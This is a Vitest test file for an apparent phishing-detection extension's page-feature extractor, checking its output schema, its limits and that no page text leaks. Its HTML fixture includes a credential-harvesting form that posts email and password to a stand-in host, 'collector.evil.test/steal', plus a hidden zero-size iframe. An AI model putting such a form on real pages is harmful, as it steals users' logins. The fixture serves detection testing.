import { expect, test } from "vitest";
import { collectPageFeatures, type PageFeatures } from "./pageFeatures";

const FIELD_TYPES = ["text", "password", "email", "tel", "hidden", "search", "number", "other"];

/** The Task 7 schema (backend PageFeatures, extra="forbid", strict). */
function assertSchema(f: PageFeatures): void {
  expect(Object.keys(f).sort()).toEqual(["external_link_count", "forms", "has_hidden_frame", "link_count"]);
  expect(Array.isArray(f.forms) && f.forms.length <= 20).toBe(true);
  for (const form of f.forms) {
    expect(Object.keys(form).sort()).toEqual([
      "action_same_registered_domain",
      "action_scheme",
      "field_types",
      "has_password_field",
      "method",
    ]);
    expect(["get", "post"]).toContain(form.method);
    expect(["http", "https", "other"]).toContain(form.action_scheme);
    expect(typeof form.action_same_registered_domain).toBe("boolean");
    expect(typeof form.has_password_field).toBe("boolean");
    expect(form.field_types.length).toBeLessThanOrEqual(20);
    for (const t of form.field_types) expect(FIELD_TYPES).toContain(t);
  }
  expect(Number.isInteger(f.link_count) && f.link_count >= 0).toBe(true);
  expect(Number.isInteger(f.external_link_count) && f.external_link_count <= f.link_count).toBe(true);
  expect(typeof f.has_hidden_frame).toBe("boolean");
}

const PAGE = `<!doctype html><html><head><title>Very Secret Title</title></head><body>
  <p>Private message for Alice 4242</p>
  <form method="post" action="https://collector.evil.test/steal">
    <input type="email" name="user" value="alice@example.test"><input type="password" name="pw">
    <input type="submit"><input type="color">
  </form>
  <form action="http://www.bank.example.test/search"><input type="search" name="q"></form>
  <form method="dialog" action="mailto:x@y.test"><input name="plain"></form>
  <a href="/home">home</a><a href="https://login.bank.example.test/">login</a>
  <a href="https://elsewhere.test/a">x</a><a href="mailto:z@z.test">mail</a><a>no href</a>
  <iframe src="https://tracker.test/" width="0" height="0"></iframe>
</body></html>`;

function load(html: string): Document {
  return new DOMParser().parseFromString(html, "text/html");
}

test("test_page_features_match_schema_exactly_and_exclude_title_and_text", () => {
  const f = collectPageFeatures(load(PAGE), "https://bank.example.test/login");
  assertSchema(f);
  expect(f).toEqual({
    forms: [
      {
        method: "post",
        action_same_registered_domain: false,
        action_scheme: "https",
        has_password_field: true,
        field_types: ["email", "password", "other", "other"],
      },
      {
        method: "get",
        action_same_registered_domain: true,
        action_scheme: "http",
        has_password_field: false,
        field_types: ["search"],
      },
      {
        method: "get",
        action_same_registered_domain: true,
        action_scheme: "other",
        has_password_field: false,
        field_types: ["text"],
      },
    ],
    link_count: 3,
    external_link_count: 1,
    has_hidden_frame: true,
  });
  const json = JSON.stringify(f);
  for (const leak of ["Secret", "Title", "Private", "Alice", "alice", "4242", "evil", "example", "://"]) {
    expect(json).not.toContain(leak);
  }
});

test("page features cap forms and fields at 20 and see no hidden frame on a plain page", () => {
  const inputs = "<input>".repeat(25);
  const f = collectPageFeatures(load(`<form>${inputs}</form>`.repeat(25)), "https://a.test/");
  assertSchema(f);
  expect(f.forms).toHaveLength(20);
  expect(f.forms[0].field_types).toHaveLength(20);
  expect(f.has_hidden_frame).toBe(false);
});

test("collectPageFeatures is self-contained, so chrome.scripting can inject it alone", () => {
  // executeScript serialises the function's source: it must not reach anything outside itself.
  const copy = new Function(`return (${collectPageFeatures.toString()})`)() as typeof collectPageFeatures;
  expect(copy(load(PAGE), "https://bank.example.test/login")).toEqual(
    collectPageFeatures(load(PAGE), "https://bank.example.test/login"),
  );
});
